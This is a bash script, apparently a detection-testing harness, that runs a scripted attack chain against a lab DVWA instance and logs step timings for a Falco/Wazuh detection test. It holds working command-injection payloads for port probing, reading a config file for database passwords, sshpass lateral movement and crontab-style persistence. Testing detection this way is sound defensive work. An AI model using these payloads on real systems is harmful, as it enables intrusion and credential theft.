#!/usr/bin/env bash
# S1 attack chain, driven from gd-kali over HTTP against DVWA's command injection
# (low security, /vulnerabilities/exec/). Writes runs/S1/<UTC ts>/steps.jsonl:
# one line per step {name, start, end, marker}, consumed by tests/lab/test_s1.py.
#
# Quoting note: `limactl shell` and `docker exec` here are called with bash's own
# argv (never an embedded `sh -c "<string>"`), so each attack payload is passed
# through as a single, unmangled argument all the way to curl's --data-urlencode.
# That sidesteps both re-quoting-by-hand and the Linux audit EXECVE hex-encoding
# that an extra shell layer would otherwise trigger for multi-word arguments.
set -euo pipefail

VM=gd-lab
ROOT="$(cd "$(dirname "${BASH_SOURCE[0]}")/../.." && pwd)"
OUT_DIR="${GD_RUN_DIR:-$ROOT/runs/S1/$(date -u +%Y%m%dT%H%M%SZ)}"  # attack console picks the dir
mkdir -p "$OUT_DIR"
STEPS="$OUT_DIR/steps.jsonl"
: > "$STEPS"
COMMANDS="$OUT_DIR/commands.jsonl"  # what the attacker sends, per step, as it starts (attack console)
: > "$COMMANDS"
# Record gd-dvwa's address so this run is scored later against the IP it had now.
limactl shell "$VM" -- sudo docker inspect -f '{{(index .NetworkSettings.Networks "gd-internal").IPAddress}}' gd-dvwa \
  > "$OUT_DIR/dvwa_ip"

vm_now() { limactl shell "$VM" -- date -u +%Y-%m-%dT%H:%M:%S.%3NZ; }
marker() { limactl shell "$VM" -- openssl rand -hex 6; }

# --- Falco cold-start gap: wait until the unit has been active >= 150s, bounded;
# fail closed (exit 1) rather than attack with a cold/absent sensor. ---
# (Falco misses the first exec(s) in its first ~1-2 min; see task-4-report concerns.)
echo "[s1] waiting for Falco to warm up (>=150s active)..."
FALCO_WARM=0
for _ in $(seq 1 24); do
  state=$(limactl shell "$VM" -- systemctl is-active falco || true)
  mono_us=$(limactl shell "$VM" -- systemctl show falco -p ActiveEnterTimestampMonotonic --value || echo 0)
  # ActiveEnterTimestampMonotonic is 0 when the unit has never been active this
  # boot; treating that as "fully warm" (uptime - 0) is the bug this guards against.
  if [ "$state" = "active" ] && [ -n "$mono_us" ] && [ "$mono_us" != "0" ]; then
    uptime_s=$(limactl shell "$VM" -- cat /proc/uptime | awk '{print $1}')
    active_s=$(awk -v u="$uptime_s" -v m="$mono_us" 'BEGIN{printf "%.0f", u - (m/1000000)}')
    if [ "$active_s" -ge 150 ]; then
      echo "[s1] falco active ${active_s}s, proceeding"
      FALCO_WARM=1
      break
    fi
    echo "[s1] falco active ${active_s}s, waiting 10s more"
  else
    echo "[s1] falco not active yet (state=$state), waiting 10s more"
  fi
  sleep 10
done
if [ "$FALCO_WARM" != 1 ]; then
  echo "[s1] FAIL: falco never reached a warm active state within the timeout" >&2
  exit 1
fi

# Positive canary: an uptime-based gate alone can't prove Falco is actually
# emitting events (vs. just being systemd-active). Fire a throwaway exec on
# gd-dvwa and confirm it shows up in Falco's own raw log before attacking for real.
CANARY=$(marker)
limactl shell "$VM" -- sudo docker exec gd-dvwa sh -c "echo falcocanary $CANARY" >/dev/null
CANARY_SEEN=0
for _ in $(seq 1 6); do
  if limactl shell "$VM" -- sudo grep -q "falcocanary $CANARY" /var/log/falco/events.json 2>/dev/null; then
    CANARY_SEEN=1
    break
  fi
  sleep 5
done
if [ "$CANARY_SEEN" != 1 ]; then
  echo "[s1] FAIL: falco did not log the warm-up canary; sensor not emitting" >&2
  exit 1
fi
echo "[s1] falco canary observed, sensor is emitting"

# --- DVWA bring-up: log in, create/reset the DB if needed, set security=low ---
echo "[s1] logging into DVWA and ensuring DB + low security..."
limactl shell "$VM" -- sudo docker exec gd-kali sh -c '
set -e
C=/tmp/dvwa.cookies; rm -f $C
tok(){ grep -oP "user_token. value=.\K[a-f0-9]+"; }
T=$(curl -s -m 30 -c $C http://gd-dvwa/login.php | tok)
curl -s -m 30 -b $C -c $C -d "username=admin&password=password&Login=Login&user_token=$T" http://gd-dvwa/login.php -o /dev/null
T=$(curl -s -m 30 -b $C -c $C http://gd-dvwa/setup.php | tok)
curl -s -m 30 -b $C -c $C -d "create_db=Create+%2F+Reset+Database&user_token=$T" http://gd-dvwa/setup.php -o /dev/null
T=$(curl -s -m 30 -c $C http://gd-dvwa/login.php | tok)
curl -s -m 30 -b $C -c $C -d "username=admin&password=password&Login=Login&user_token=$T" http://gd-dvwa/login.php -o /dev/null
T=$(curl -s -m 30 -b $C -c $C http://gd-dvwa/security.php | tok)
curl -s -m 30 -b $C -c $C -d "security=low&seclev_submit=Submit&user_token=$T" http://gd-dvwa/security.php -o /dev/null
'

SSH_OPTS=(-o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null
          -o PreferredAuthentications=password -o PubkeyAuthentication=no)

inject() {
  # $1 = ip-field payload, run as: ping -c4 <this> (DVWA low security, no CSRF token
  # on this page). Passed as a single argv item straight to curl; no nested shell.
  # -m 90: a contained (paused/isolated) dvwa makes the step fail instead of hanging.
  limactl shell "$VM" -- sudo docker exec gd-kali curl -s -m 90 \
    -b /tmp/dvwa.cookies -c /tmp/dvwa.cookies \
    --data-urlencode "ip=$1" --data-urlencode "Submit=Submit" \
    http://gd-dvwa/vulnerabilities/exec/
}

# Set S1_SKIP_ATTACK=1 to record step windows without actually attacking, for
# proving the detection test can't pass vacuously (see task-6-report.md). Not
# used by a normal `make s1` run.
SKIP_ATTACK="${S1_SKIP_ATTACK:-0}"

run_step() {
  # $1 name, $2 payload, $3 marker, $4.. required substrings (grep -qiF, each)
  # that must appear in the HTTP response before the step counts as "ran".
  local name="$1" payload="$2" mk="$3"; shift 3
  local start resp end
  start=$(vm_now)
  # For the attack console, only when really sent. JSON via python so quotes survive; display only, never fatal.
  if [ "$SKIP_ATTACK" != 1 ]; then
    python3 -c 'import json, sys; print(json.dumps({"name": sys.argv[1], "start": sys.argv[2], "target": "gd-dvwa ping form (runs: ping -c 4 <input>)", "command": sys.argv[3]}))' \
      "$name" "$start" "$payload" >> "$COMMANDS" || true
  fi
  if [ "$SKIP_ATTACK" = 1 ]; then
    resp=""
  else
    resp=$(inject "$payload")
  fi
  end=$(vm_now)
  if [ "$SKIP_ATTACK" != 1 ]; then
    for substr in "$@"; do
      if ! printf '%s' "$resp" | grep -qiF -- "$substr"; then
        echo "[s1] FAIL: step $name did not show expected output ('$substr')" >&2
        exit 1
      fi
    done
  fi
  printf '{"name":"%s","start":"%s","end":"%s","marker":"%s"}\n' "$name" "$start" "$end" "$mk" >> "$STEPS"
  echo "[s1] $name: $start -> $end (marker=$mk)"
  hold_if "$name"
}

hold_if() {
  # S1_HOLD_AFTER=<step>: wait after that step (demo: approve containment, then the attack resumes).
  # The attack console's Continue removes the hold file; gives up after 10 minutes and carries on.
  [ "${S1_HOLD_AFTER:-}" = "$1" ] || return 0
  touch "$OUT_DIR/hold"
  echo "[s1] holding after $1 (Continue in the attack console, or rm $OUT_DIR/hold)"
  local waited=0
  while [ -e "$OUT_DIR/hold" ] && [ "$waited" -lt 600 ]; do sleep 1; waited=$((waited + 1)); done
  rm -f "$OUT_DIR/hold"
  echo "[s1] resuming after $1"
}

require_file() {
  # Post-check run directly via docker exec (not through the HTTP response):
  # confirms the marker-bearing file the step wrote actually exists and is non-empty.
  local container="$1" path="$2"
  if [ "$SKIP_ATTACK" = 1 ]; then return 0; fi
  if ! limactl shell "$VM" -- sudo docker exec "$container" test -s "$path"; then
    echo "[s1] FAIL: expected file $path not found/empty in $container" >&2
    exit 1
  fi
}

settle() {
  # Gap between steps: the Wazuh pipeline (Zeek log rotation/harvest, filebeat,
  # auditd->ossec->filebeat) indexes events several seconds after they actually
  # happen (observed ~1-10s). test_s1.py caps each step's detection window at
  # the NEXT step's start, so without a real gap here that cap can arrive before
  # this step's own event has even been indexed yet -- a false "missed" that has
  # nothing to do with detection, just pipeline lag racing the next step's start.
  if [ "$SKIP_ATTACK" = 1 ]; then return 0; fi
  sleep 15
}

echo "[s1] initial_access (T1190): command injection spawns a shell on gd-dvwa"
M=$(marker)
run_step initial_access "127.0.0.1 ; echo marker $M" "$M" "marker $M"
settle

echo "[s1] discovery (T1046): port probes to gd-internal hosts"
M=$(marker)
# nc -z prints nothing on its own; && echo proves each probe actually connected.
run_step discovery \
  "127.0.0.1 ; nc -z -w1 gd-redis 6379 && echo probe $M 6379 ; nc -z -w1 gd-ssh 22 && echo probe $M 22 ; nc -z -w1 gd-postgres 5432 && echo probe $M 5432" \
  "$M" "probe $M 6379" "probe $M 22" "probe $M 5432"
settle

echo "[s1] credential_access (T1552.001): read DVWA's config file"
M=$(marker)
run_step credential_access "127.0.0.1 ; cat /var/www/html/config/config.inc.php | tee /tmp/cred.$M" "$M" "db_password"
require_file gd-dvwa "/tmp/cred.$M"
settle

echo "[s1] lateral_movement (T1021.004): sshpass into gd-ssh as labuser"
run_step lateral_movement "127.0.0.1 ; sshpass -p labuser ssh ${SSH_OPTS[*]} labuser@gd-ssh whoami" "" "labuser"
settle

echo "[s1] collection_redis (T1005): dump redis keys"
run_step collection_redis "127.0.0.1 ; redis-cli -h gd-redis PING ; redis-cli -h gd-redis KEYS '*'" "" "PONG"
settle

echo "[s1] persistence (T1053.003): stage a crontab-style entry on gd-ssh"
# gd-ssh has no cron/crontab binary (none of our pinned images install one; see
# runbook), so the entry is written straight into a file the compromised labuser
# account can write, via the same ssh pivot as lateral_movement.
M=$(marker)
run_step persistence "127.0.0.1 ; sshpass -p labuser ssh ${SSH_OPTS[*]} labuser@gd-ssh \"printf '%s\\n' '* * * * * true' | tee -a /home/labuser/crontab.$M\"" "$M" "* * * * * true"
require_file gd-ssh "/home/labuser/crontab.$M"

echo "[s1] done. steps: $STEPS"
